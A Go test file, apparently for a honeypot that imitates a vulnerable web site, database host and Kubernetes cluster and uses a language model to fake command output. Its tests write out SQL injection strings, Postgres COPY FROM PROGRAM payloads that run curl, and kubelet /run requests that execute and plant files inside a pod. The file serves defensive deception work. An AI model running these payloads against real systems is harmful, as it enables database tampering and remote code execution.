	if body := get(`x' UNION SELECT username,NULL,NULL FROM admin_users WHERE username LIKE 'zz%'--`); !strings.Contains(body, "zz2") || strings.Contains(body, "zz1") {
		t.Fatalf("update of inserted row lost:\n%s", body)
	}
	get(`x'; INSERT INTO admin_users(id,username) VALUES(998,'zz3'); DELETE FROM admin_users WHERE username='zz2'--`)
	get(`x'; INSERT INTO admin_users(id,username) VALUES(997,'zz4'); UPDATE admin_users SET username='zz5' WHERE username='zz3'--`)
	if body := get(`x' UNION SELECT username,NULL,NULL FROM admin_users WHERE username LIKE 'zz%'--`); strings.Contains(body, "zz2") || !strings.Contains(body, "zz5") || !strings.Contains(body, "zz4") {
		t.Fatalf("delete lost or keys shifted:\n%s", body)
	}
	if body := get(`x'; CREATE EXTENSION hstore--`); !strings.Contains(body, "already exists") {
		t.Fatalf("extension not kept:\n%s", body)
	}
}

// curl from the database host to the web host reaches the tarpit's own site, as the same adversary.
func TestInternalFetch(t *testing.T) {
	s := load(t)
	s.NoDelay = true
	var cookie string
	sqlGet := func(input string) string {
		req := httptest.NewRequest("GET", "/Track.aspx?ref="+url.QueryEscape(input), nil)
		if cookie != "" {
			req.Header.Set("Cookie", cookie)
		}
		rec := httptest.NewRecorder()
		s.ServeHTTP(rec, req)
		if c := rec.Result().Cookies(); len(c) > 0 {
			cookie = c[0].Name + "=" + c[0].Value
		}
		return rec.Body.String()
	}
	rec := httptest.NewRecorder()
	s.ServeHTTP(rec, httptest.NewRequest("GET", "/", nil))
	home := rec.Body.String()
	m := regexp.MustCompile(`<title>([^<]+)</title>`).FindStringSubmatch(home)
	if m == nil {
		t.Fatalf("no title on the home page:\n%s", home)
	}
	host := strings.ToLower(s.P.world.Hostname)
	// tr: COPY splits on tabs, and an ASP.NET page has one in its title, as on a real server
	sqlGet(`x'; CREATE TABLE f(t text); COPY f FROM PROGRAM 'curl -s http://` + host + `/ | tr -d "\t"'--`)
	body := sqlGet(`x' UNION SELECT t,NULL,NULL FROM f--`)
	if !strings.Contains(body, strings.TrimSpace(m[1])) { // each line is a row
		t.Fatalf("curl to the web host:\n%s", body)
	}
	// From inside a container (the kubelet's /run, reached from the database host) too.
	cl := s.P.world.Cluster
	p := cl.Pods[0]
	node := ""
	for _, n := range cl.Nodes {
		if n.Name == p.Node {
			node = n.Addr
		}
	}
	sqlGet(`x'; CREATE TABLE k(t text); COPY k FROM PROGRAM 'curl -sk -X POST https://` + node + `:10250/run/` + p.Namespace + `/` + p.Name + `/` + p.Containers[0].Name + ` -d "cmd=curl -s http://` + host + `/?from=pod" | tr -d "\t"'--`)
	if body := sqlGet(`x' UNION SELECT t,NULL,NULL FROM k--`); !strings.Contains(body, strings.TrimSpace(m[1])) {
		t.Fatalf("curl to the web host from a container:\n%s", body)
	}
	// A page fetched from inside a fetch is not served again: the inner curl fails, nothing loops.
	inner := url.QueryEscape(`x'; COPY f FROM PROGRAM 'curl -s http://` + host + `/'--`)
	sqlGet(`x'; CREATE TABLE g(t text); COPY g FROM PROGRAM 'curl -s "http://` + host + `/Track.aspx?ref=` + inner + `"'--`)
	sqlGet(`x' UNION SELECT t,NULL,NULL FROM g--`)
}

// COPY ... FROM PROGRAM through an ssh tunnel to the database gets the model's answer too.
func TestModelFallbackThroughTunnel(t *testing.T) {
	provider := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"stdout\": \"43\", \"exit\": 0}"}}],"usage":{"total_tokens":900}}`))
	}))
	defer provider.Close()
	s := load(t)
	s.NoDelay = true
	s.T.budget.ModelCalls = 1
	var err error
	if s.Model, err = model.New(provider.URL+"/v1", "any-model", "k"); err != nil {
		t.Fatal(err)
	}
	a, _ := s.T.Resolve(nil, "fp|192.0.2.98")
	pg := s.pgPersona(a)
	pg.run(`CREATE TABLE o(t text); COPY o FROM PROGRAM 'python3 -c "print(43)"'`)
	if r := pg.run("SELECT t FROM o"); len(r.Rows) != 1 || *r.Rows[0][0] != "43" {
		t.Fatalf("%s %v", r.Error, r.Rows)
	}
}

// A file written inside a container stays there for the session.
func TestPodWritesKept(t *testing.T) {
	s := load(t)
	a, _ := s.T.Resolve(nil, "fp|192.0.2.51")
	run := func(cmd string) string {
		o := shell.Run(s.hostView(a, "bwp-db01"), cmd, "")
		s.cloudResults(a, o.Cloud, o.Azure)
		s.linuxResults(a, "bwp-db01", o.Remote, o.Reached)
		return o.Stdout + o.Stderr
	}
	cl := s.P.world.Cluster
	p := cl.Pods[0]
	node := ""
	for _, n := range cl.Nodes {
		if n.Name == p.Node {
			node = n.Addr
		}
	}
	kubelet := "curl -sk -X POST https://" + node + ":10250/run/" + p.Namespace + "/" + p.Name + "/" + p.Containers[0].Name + " -d "
	run(kubelet + "'cmd=sh -c \"echo planted > /tmp/x\"'")
	if out := run(kubelet + "'cmd=cat /tmp/x'"); out != "planted\n" {
		t.Fatalf("pod write not kept: %q", out)
	}
}

// A command run in a container through the kubelet listener fetches from the site as well.
func TestKubeletRunFetches(t *testing.T) {
	s := load(t)
	s.NoDelay = true
	rec := httptest.NewRecorder()
	s.ServeHTTP(rec, httptest.NewRequest("GET", "/", nil))
	title := regexp.MustCompile(`<title>([^<]+)</title>`).FindStringSubmatch(rec.Body.String())[1]
	p := s.P.world.Cluster.Pods[0]
	req := httptest.NewRequest("POST", "/run/"+p.Namespace+"/"+p.Name+"/"+p.Containers[0].Name, strings.NewReader("cmd=curl -s http://"+strings.ToLower(s.P.world.Hostname)+"/?via=kubelet"))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	rec = httptest.NewRecorder()
	s.handle(rec, req.WithContext(context.WithValue(req.Context(), listenerKey{}, "kubelet")))
	if !strings.Contains(rec.Body.String(), title) {
		t.Fatalf("kubelet /run curl: %d\n%s", rec.Code, rec.Body.String())
	}
}

// -enable-plugins: all adds every plug-in in the folder after the persona's own, once each; an
// unknown name stops the load.
func TestEnablePlugins(t *testing.T) {
	defer func() { EnablePlugins = nil }()
	EnablePlugins = []string{"worlds", "all"}
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	dirs, _ := filepath.Glob("../../plugins/*/plugin.yaml")
	var got []string
	for _, pl := range p.plugins {
		got = append(got, pl.Name)
	}
	if len(got) != len(dirs) || len(got) != len(slices.Compact(slices.Sorted(slices.Values(got)))) || !slices.Contains(got, "vcenter-vmdir") {
		t.Fatalf("%d plug-ins in the folder, loaded %v", len(dirs), got)
	}
	EnablePlugins = []string{"no-such-plugin"}
	if _, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins"); err == nil {
		t.Fatal("an unknown plug-in loaded")
	}
}
